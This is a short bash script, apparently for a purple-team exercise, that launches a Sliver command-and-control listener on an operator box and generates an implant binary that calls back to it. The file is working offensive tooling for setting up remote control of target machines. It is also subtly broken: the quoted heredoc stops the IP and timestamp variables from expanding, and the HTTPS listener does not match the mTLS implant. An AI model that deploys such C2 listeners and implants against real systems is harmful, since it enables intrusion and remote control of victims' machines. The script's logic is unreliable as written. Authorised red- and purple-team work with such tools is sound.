#!/bin/bash
# Start a Sliver HTTPS listener on port 443 (operator box).
# The listener is bound to the operator box IP, NOT the in-scope network.
set -euo pipefail
OP_IP=${OP_IP:-$(hostname -I | awk '{print $1}')}
echo "[+] Starting Sliver HTTPS listener on ${OP_IP}:443"
sliver > /tmp/sliver.log 2>&1 <<'SLIVER_EOF'
https
generate --mtls ${OP_IP} --save /opt/purple-team/loot/sliver_implant_$(date +%s).bin
SLIVER_EOF
echo "[+] Sliver listener up. See /tmp/sliver.log for the session."
